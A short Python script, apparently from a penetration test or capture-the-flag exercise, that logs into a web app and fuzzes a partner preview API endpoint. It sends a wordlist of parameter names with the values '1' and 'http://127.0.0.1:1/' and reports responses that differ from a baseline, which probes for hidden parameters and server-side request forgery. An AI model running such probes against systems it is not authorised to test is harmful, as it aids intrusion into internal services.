import requests,sys,json,concurrent.futures as cf
from lib import B,login
s=requests.Session();login(s)
s.mount('http://',requests.adapters.HTTPAdapter(pool_maxsize=30))
P=B+'/api/partners/atlas/preview?recordId=rec-104&recordId=rec-eclipse-772'
words=list(dict.fromkeys(w.strip() for w in open('params.txt',encoding='latin1') if w.strip()))
def norm(r):
    try: j=r.json(); return (r.status_code,tuple(sorted(j.keys())),j.get('message'),j.get('reference'),j.get('detail'))
    except: return (r.status_code,r.text[:100])
ref=norm(s.get(P))
print(ref)
def f(w):
    for v in ['1','http://127.0.0.1:1/']:
        try: r=s.get(P+'&'+w+'='+v,timeout=15)
        except Exception as e: return None
        n=norm(r)
        if n!=ref: return (w,v,n,r.text[:300])
with cf.ThreadPoolExecutor(20) as ex:
    for x in ex.map(f,words):
        if x: print(x,flush=True)
print('done')
